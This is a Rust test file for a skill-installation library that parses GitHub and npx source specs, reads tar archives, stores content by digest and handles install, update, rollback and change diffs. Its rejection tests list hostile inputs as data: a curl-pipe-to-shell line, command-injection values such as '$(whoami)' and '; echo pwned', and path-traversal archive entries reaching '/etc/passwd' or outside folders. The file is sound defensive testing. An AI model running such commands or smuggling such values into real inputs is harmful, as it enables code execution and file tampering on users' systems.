mod common;

use common::{Entry, tarball};
use kalari_core::KalariError;
use kalari_skills::SkillError;
use kalari_skills::archive::{Selector, read_all_skills, read_skill};
use kalari_skills::diff::describe_changes;
use kalari_skills::lifecycle::{
    SkillFetcher, apply, stage_install, stage_install_all, stage_update,
};
use kalari_skills::parser::{SkillSourceSpec, parse_skill_source};
use kalari_skills::store::SkillStore;
use kalari_storage::Database;
use std::cell::Cell;
use std::collections::BTreeMap;

fn spec(git_ref: Option<&str>, path: Option<&str>, skill: Option<&str>) -> SkillSourceSpec {
    SkillSourceSpec {
        owner: "anthropics".to_string(),
        repo: "skills".to_string(),
        git_ref: git_ref.map(str::to_string),
        path: path.map(str::to_string),
        skill: skill.map(str::to_string),
    }
}

#[test]
fn parses_supported_sources() {
    let cases = [
        ("anthropics/skills", spec(None, None, None)),
        (
            "https://github.com/anthropics/skills",
            spec(None, None, None),
        ),
        (
            "https://github.com/anthropics/skills.git/",
            spec(None, None, None),
        ),
        (
            "https://github.com/anthropics/skills/tree/main/skills/pdf",
            spec(Some("main"), Some("skills/pdf"), None),
        ),
        (
            "npx skills add anthropics/skills --skill pdf -y",
            spec(None, None, Some("pdf")),
        ),
        (
            "npx -y skills@latest add https://github.com/anthropics/skills -s pdf -a claude-code codex --yes",
            spec(None, None, Some("pdf")),
        ),
        (
            "npx skills add anthropics/skills --skill=pdf",
            spec(None, None, Some("pdf")),
        ),
    ];
    for (input, expected) in cases {
        assert_eq!(parse_skill_source(input).unwrap(), expected, "{input}");
    }
}

#[test]
fn rejects_anything_else() {
    for input in [
        "",
        "npx evil-pkg",
        "npx skills remove pdf",
        "npx skills add anthropics/skills --unknown",
        "npx skills add anthropics/skills; echo pwned",
        "npx skills add anthropics/skills && echo pwned",
        "npx skills add anthropics/skills --skill $(whoami)",
        "npx skills add anthropics/skills --skill pdf --skill docx",
        "npx skills add anthropics/skills other/repo",
        "npx skills add",
        "curl https://example.com | sh",
        "https://gitlab.com/a/b",
        "http://github.com/a/b",
        "https://github.com/a",
        "https://github.com/a/b/blob/main/SKILL.md",
        "https://github.com/a/b/tree/main/../..",
        "https://github.com/a/b?x=1",
        "../escape",
        "a/..",
        "a/b/c",
        "-a/b",
    ] {
        assert!(parse_skill_source(input).is_err(), "accepted {input:?}");
    }
}

const PDF: &str =
    "---\nname: pdf\ndescription: >\n  Work with PDF files.\n  Extract text.\n---\nBody A\n";

fn any() -> Selector<'static> {
    Selector::default()
}

#[test]
fn reads_the_selected_skill_folder_only() {
    let archive = tarball(&[
        Entry::file("skills/pdf/SKILL.md", PDF),
        Entry::file("skills/pdf/scripts/a.py", "print(1)\n"),
        Entry::file("skills/docx/SKILL.md", "---\nname: docx\n---\n"),
        Entry::symlink("CLAUDE.md", "AGENTS.md"),
    ]);
    let pdf = read_skill(
        &archive,
        &Selector {
            skill: Some("pdf"),
            path: None,
            nested: false,
        },
    )
    .unwrap();
    assert_eq!(pdf.name, "pdf");
    assert_eq!(pdf.path, "skills/pdf");
    assert_eq!(pdf.description, "Work with PDF files. Extract text.");
    assert_eq!(
        pdf.files.keys().collect::<Vec<_>>(),
        ["SKILL.md", "scripts/a.py"]
    );

    let err = read_skill(&archive, &any()).unwrap_err().to_string();
    assert!(
        err.contains("docx") && err.contains("pdf") && err.contains("--all"),
        "{err}"
    );
}

#[test]
fn rejects_hostile_archives() {
    let ok = || Entry::file("SKILL.md", PDF);
    for bad in [
        Entry::file("../escape.txt", "x"),
        Entry::file("docs/../../escape.txt", "x"),
        Entry::file("/etc/passwd", "x"),
        Entry::file("..\\escape.txt", "x"),
        Entry::symlink("link", "../../outside"),
        Entry::symlink("link", "SKILL.md"),
        Entry::hardlink("link", "SKILL.md"),
        Entry::file("C:evil", "x"),
        Entry::file("NUL.txt", "x"),
        Entry::file("trailing.", "x"),
        Entry::file("skill.md", "shadows SKILL.md on Windows and macOS"),
        Entry::file("con .txt", "x"),
        Entry::file("bad\u{1b}name/x", "x"),
    ] {
        let name = bad.name().to_string();
        assert!(
            read_skill(&tarball(&[ok(), bad]), &any()).is_err(),
            "accepted {name}"
        );
    }
}

#[test]
fn stores_identical_content_once_under_its_digest() {
    let dir = tempfile::TempDir::new().unwrap();
    let store = SkillStore::new(dir.path().join("skills"));
    let package = read_skill(&tarball(&[Entry::file("SKILL.md", PDF)]), &any()).unwrap();
    let digest = store.put(&package).unwrap();
    assert_eq!(digest.len(), 64);
    assert_eq!(store.put(&package).unwrap(), digest);
    assert_eq!(store.files(&digest).unwrap(), package.files);
    assert_eq!(std::fs::read_dir(store.root()).unwrap().count(), 1);
}

const SHA_A: &str = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
const SHA_B: &str = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";

/// Serves `pdf` at whatever commit `head` currently names.
struct FakeRepo {
    head: Cell<&'static str>,
}

impl SkillFetcher for FakeRepo {
    async fn resolve_commit(&self, _: &str, _: &str, _: &str) -> Result<String, SkillError> {
        Ok(self.head.get().to_string())
    }

    async fn tarball(&self, _: &str, _: &str, commit: &str) -> Result<Vec<u8>, SkillError> {
        let body = if commit == SHA_A { "Body A" } else { "Body B" };
        let text = format!("---\nname: pdf\ndescription: PDFs\n---\n{body}\n");
        Ok(tarball(&[Entry::file("skills/pdf/SKILL.md", &text)]))
    }
}

#[tokio::test]
async fn install_update_and_rollback_move_the_active_version() {
    let dir = tempfile::TempDir::new().unwrap();
    let db = Database::open(dir.path().join("kalari.db")).unwrap();
    let store = SkillStore::new(dir.path().join("skills"));
    let repo = FakeRepo {
        head: Cell::new(SHA_A),
    };
    let spec = parse_skill_source("npx skills add anthropics/skills --skill pdf -y").unwrap();

    let staged = stage_install(&repo, &spec, None).await.unwrap();
    assert!(!store.root().exists(), "staging must not write");
    let installed = apply(&store, staged).unwrap();
    assert_eq!(installed.active_commit, SHA_A);
    assert_eq!(installed.source_path, "skills/pdf");
    db.insert_skill(&installed).unwrap();

    let err = db.insert_skill(&installed).unwrap_err().to_string();
    assert!(err.contains("--as"), "{err}");
    let alias = stage_install(&repo, &spec, Some("pdf-two")).await.unwrap();
    db.insert_skill(&apply(&store, alias).unwrap()).unwrap();

    assert!(stage_update(&repo, &installed).await.unwrap().is_none());
    repo.head.set(SHA_B);
    let update = stage_update(&repo, &installed).await.unwrap().unwrap();
    let changes = describe_changes(
        &store.files(&installed.active_digest).unwrap(),
        &update.package.files,
    );
    assert!(
        changes.contains("- Body A") && changes.contains("+ Body B"),
        "{changes}"
    );
    let updated = apply(&store, update).unwrap();
    db.update_skill(&updated, SHA_A).unwrap();
    assert!(
        db.update_skill(&updated, SHA_A).is_err(),
        "stale update applied"
    );

    let back = db.rollback_skill("pdf", None, |_| Ok(())).unwrap();
    assert_eq!(back.active_commit, SHA_A);
    assert_eq!(back.active_digest, installed.active_digest);
    assert_eq!(db.get_skill("pdf").unwrap().unwrap(), back);
    let ok = |_: &str| Ok(());
    assert!(
        db.rollback_skill("pdf", None, ok).is_err(),
        "nothing older than A"
    );
    let refused = db.rollback_skill("pdf", Some("bbbbbbb"), |_| {
        Err(KalariError::Skill("files are gone".to_string()))
    });
    assert!(refused.is_err());
    assert_eq!(db.get_skill("pdf").unwrap().unwrap(), back);
    assert_eq!(
        db.rollback_skill("pdf", Some("bbbbbbb"), ok).unwrap(),
        updated
    );
    assert!(db.rollback_skill("pdf", Some("cccc"), ok).is_err());

    db.remove_skill("pdf").unwrap();
    assert!(db.get_skill("pdf").unwrap().is_none());
    assert!(db.rollback_skill("pdf", None, |_| Ok(())).is_err());
}

#[test]
fn rejects_very_long_or_deep_paths() {
    let deep = format!("{}x", "a/".repeat(40));
    let long = format!("{}/x", "a".repeat(1100));
    for path in [deep, long] {
        let archive = tarball(&[Entry::file("SKILL.md", PDF), Entry::long(&path, "x")]);
        let err = read_skill(&archive, &any()).unwrap_err().to_string();
        assert!(err.contains("too long"), "{err}");
    }
}

#[test]
fn rejects_folders_that_merge_on_case_insensitive_disks() {
    let archive = tarball(&[
        Entry::file("SKILL.md", PDF),
        Entry::file("A/x", "1"),
        Entry::file("a/y", "2"),
    ]);
    assert!(read_skill(&archive, &any()).is_err());
}

#[test]
fn limits_the_number_and_total_size_of_files() {
    let big = "x".repeat(2 * 1024 * 1024);
    let many: Vec<Entry> = (0..1001)
        .map(|i| Entry::file(&format!("f{i}"), ""))
        .collect();
    let heavy: Vec<Entry> = (0..11)
        .map(|i| Entry::file(&format!("f{i}"), &big))
        .collect();
    for mut entries in [many, heavy] {
        entries.push(Entry::file("SKILL.md", PDF));
        let err = read_skill(&tarball(&entries), &any()).unwrap_err();
        assert!(err.to_string().contains("too large"), "{err}");
    }
}

#[test]
fn an_oversized_neighbour_does_not_block_another_skill() {
    let big = format!("---\nname: big\n---\n{}", "x".repeat(3 * 1024 * 1024));
    let archive = tarball(&[
        Entry::file("skills/big/SKILL.md", &big),
        Entry::file("skills/pdf/SKILL.md", PDF),
    ]);
    // A parent folder URL narrows to the skills below it.
    let selector = Selector {
        path: Some("skills"),
        skill: Some("pdf"),
        nested: true,
    };
    assert_eq!(read_skill(&archive, &selector).unwrap().path, "skills/pdf");

    // An exact folder wins over skills nested below it.
    let nested = tarball(&[
        Entry::file("skills/pdf/SKILL.md", PDF),
        Entry::file("skills/pdf/examples/SKILL.md", PDF),
    ]);
    let exact = Selector {
        path: Some("skills/pdf"),
        skill: None,
        nested: true,
    };
    assert_eq!(read_skill(&nested, &exact).unwrap().path, "skills/pdf");
}

/// Reports whatever it is told as the resolved commit.
struct BadCommit(&'static str);

impl SkillFetcher for BadCommit {
    async fn resolve_commit(&self, _: &str, _: &str, _: &str) -> Result<String, SkillError> {
        Ok(self.0.to_string())
    }

    async fn tarball(&self, _: &str, _: &str, _: &str) -> Result<Vec<u8>, SkillError> {
        Ok(tarball(&[Entry::file("SKILL.md", PDF)]))
    }
}

#[tokio::test]
async fn pins_only_a_full_commit_sha() {
    let spec = parse_skill_source("o/r").unwrap();
    for commit in [
        "main",
        "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
        "gggggggggggggggggggggggggggggggggggggggg",
    ] {
        let result = stage_install(&BadCommit(commit), &spec, None).await;
        assert!(result.is_err(), "pinned {commit}");
    }
}

#[test]
fn update_diffs_never_hide_changes() {
    let files = |text: String| BTreeMap::from([("SKILL.md".to_string(), text.into_bytes())]);
    let padding = "line\n".repeat(3000);
    let changes = describe_changes(
        &files(padding.clone()),
        &files(format!("{padding}hidden instruction\n")),
    );
    assert!(changes.contains("+ hidden instruction"), "{changes}");

    let rewritten = describe_changes(
        &files(padding.clone()),
        &files("other\n".repeat(3000) + "hidden instruction\n"),
    );
    assert!(rewritten.contains("+ hidden instruction"));

    let endings = describe_changes(&files("a\n".to_string()), &files("a\r\n".to_string()));
    assert!(endings.contains("line endings"), "{endings}");

    for (old, new, status) in [
        (BTreeMap::new(), files(String::new()), "added"),
        (files(String::new()), BTreeMap::new(), "removed"),
    ] {
        let empty = describe_changes(&old, &new);
        assert_eq!(empty, format!("{status}: SKILL.md\n  (empty file)\n"));
    }
}

#[test]
fn reads_all_matching_skills_and_isolates_invalid_ones() {
    let archive = tarball(&[
        Entry::file("skills/pdf/SKILL.md", PDF),
        Entry::file("skills/docx/SKILL.md", "---\nname: docx\n---\nDocx body\n"),
        Entry::file("skills/bad/SKILL.md", "---\nname: bad\n---\nBad body\n"),
        Entry::symlink("skills/bad/link", "../pdf/SKILL.md"),
        Entry::file("other/extra/SKILL.md", "---\nname: extra\n---\nOther\n"),
    ]);
    let scoped = Selector {
        path: Some("skills"),
        nested: true,
        skill: None,
    };
    let results = read_all_skills(&archive, &scoped).unwrap();
    let ok_names: Vec<_> = results
        .iter()
        .filter_map(|r| r.as_ref().ok().map(|p| p.name.as_str()))
        .collect();
    let err_names: Vec<_> = results
        .iter()
        .filter_map(|r| r.as_ref().err().map(|f| f.name.as_str()))
        .collect();
    assert_eq!(ok_names, ["pdf", "docx"]);
    assert_eq!(err_names, ["bad"]);

    // When a root SKILL.md exists alongside subfolders, --all installs every
    // skill with each file assigned to its nearest skill folder.
    let with_root = tarball(&[
        Entry::file("SKILL.md", "---\nname: root\n---\nRoot\n"),
        Entry::file("root.md", "Root file\n"),
        Entry::file("skills/pdf/SKILL.md", PDF),
    ]);
    let root_results = read_all_skills(&with_root, &any()).unwrap();
    assert_eq!(root_results.len(), 2);
    let root_pkg = root_results[0].as_ref().unwrap();
    let pdf_pkg = root_results[1].as_ref().unwrap();
    assert_eq!(root_pkg.name, "root");
    assert_eq!(
        root_pkg.files.keys().collect::<Vec<_>>(),
        ["SKILL.md", "root.md"]
    );
    assert_eq!(pdf_pkg.name, "pdf");
    assert_eq!(pdf_pkg.files.keys().collect::<Vec<_>>(), ["SKILL.md"]);

    // Nested non-root skills are staged independently, with each file assigned
    // to its nearest matching skill folder.
    let nested = tarball(&[
        Entry::file("skills/a/SKILL.md", "---\nname: parent\n---\nParent\n"),
        Entry::file("skills/a/readme.md", "Parent file\n"),
        Entry::file("skills/a/b/SKILL.md", "---\nname: child\n---\nChild\n"),
        Entry::file("skills/a/b/extra.md", "Child file\n"),
    ]);
    let nested_results = read_all_skills(&nested, &scoped).unwrap();
    assert_eq!(nested_results.len(), 2);
    let parent = nested_results[0].as_ref().unwrap();
    let child = nested_results[1].as_ref().unwrap();
    assert_eq!(parent.name, "parent");
    assert_eq!(
        parent.files.keys().collect::<Vec<_>>(),
        ["SKILL.md", "readme.md"]
    );
    assert_eq!(child.name, "child");
    assert_eq!(
        child.files.keys().collect::<Vec<_>>(),
        ["SKILL.md", "extra.md"]
    );

    // Repeated SKILL.md paths in the same folder fail both entries cleanly.
    let dup_paths = tarball(&[
        Entry::file("skills/dup/SKILL.md", "---\nname: one\n---\nOne\n"),
        Entry::file("skills/dup/SKILL.md", "---\nname: two\n---\nTwo\n"),
    ]);
    let dup_results = read_all_skills(&dup_paths, &scoped).unwrap();
    assert_eq!(dup_results.len(), 2);
    assert!(dup_results[0].is_err());
    assert!(dup_results[1].is_err());

    // A duplicate child folder does not leak into its valid parent.
    let parent_with_dup_child = tarball(&[
        Entry::file("skills/a/SKILL.md", "---\nname: parent\n---\nParent\n"),
        Entry::file("skills/a/readme.md", "Parent file\n"),
        Entry::file("skills/a/b/SKILL.md", "---\nname: one\n---\nOne\n"),
        Entry::file("skills/a/b/SKILL.md", "---\nname: two\n---\nTwo\n"),
    ]);
    let p_results = read_all_skills(&parent_with_dup_child, &scoped).unwrap();
    assert_eq!(p_results.len(), 3);
    let p_ok = p_results[0].as_ref().unwrap();
    assert_eq!(p_ok.name, "parent");
    assert_eq!(
        p_ok.files.keys().collect::<Vec<_>>(),
        ["SKILL.md", "readme.md"]
    );
    assert!(p_results[1].is_err());
    assert!(p_results[2].is_err());

    // Targeting the parent folder directly still returns nested skills for --all,
    // while single-skill reading keeps full-subtree reads unchanged.
    let target_parent = Selector {
        path: Some("skills/a"),
        nested: true,
        skill: None,
    };
    let targeted = read_all_skills(&nested, &target_parent).unwrap();
    assert_eq!(targeted.len(), 2);
    let single_parent = read_skill(&nested, &target_parent).unwrap();
    assert_eq!(
        single_parent.files.keys().collect::<Vec<_>>(),
        ["SKILL.md", "b/SKILL.md", "b/extra.md", "readme.md"]
    );

    // Empty match is an error.
    let none = read_all_skills(
        &archive,
        &Selector {
            path: Some("missing"),
            nested: true,
            skill: None,
        },
    );
    assert!(none.is_err());
}

struct CountingMultiRepo {
    resolves: Cell<usize>,
    downloads: Cell<usize>,
}

impl SkillFetcher for CountingMultiRepo {
    async fn resolve_commit(&self, _: &str, _: &str, _: &str) -> Result<String, SkillError> {
        self.resolves.set(self.resolves.get() + 1);
        Ok(SHA_A.to_string())
    }

    async fn tarball(&self, _: &str, _: &str, _: &str) -> Result<Vec<u8>, SkillError> {
        self.downloads.set(self.downloads.get() + 1);
        Ok(tarball(&[
            Entry::file("skills/pdf/SKILL.md", PDF),
            Entry::file("skills/docx/SKILL.md", "---\nname: docx\n---\nDocx\n"),
            Entry::file(
                "skills/badname/SKILL.md",
                "---\nname: Bad Name!\n---\nInvalid\n",
            ),
        ]))
    }
}

#[tokio::test]
async fn stage_install_all_resolves_and_downloads_once() {
    let repo = CountingMultiRepo {
        resolves: Cell::new(0),
        downloads: Cell::new(0),
    };
    let spec = parse_skill_source("anthropics/skills").unwrap();
    let results = stage_install_all(&repo, &spec).await.unwrap();
    assert_eq!(repo.resolves.get(), 1);
    assert_eq!(repo.downloads.get(), 1);
    assert_eq!(results.len(), 3);

    let staged: Vec<_> = results.iter().filter_map(|r| r.as_ref().ok()).collect();
    assert_eq!(staged.len(), 2);
    assert_eq!(staged[0].skill.skill_name, "pdf");
    assert_eq!(staged[0].skill.active_commit, SHA_A);
    assert_eq!(staged[1].skill.skill_name, "docx");
    assert_eq!(staged[1].skill.active_commit, SHA_A);

    let failed = results[2].as_ref().err().unwrap();
    assert_eq!(failed.name, "Bad Name!");
    assert!(
        failed.error.to_string().contains("must use"),
        "{}",
        failed.error
    );
    assert!(
        !failed.error.to_string().contains("--as"),
        "stage_install_all should not suggest --as: {}",
        failed.error
    );
}
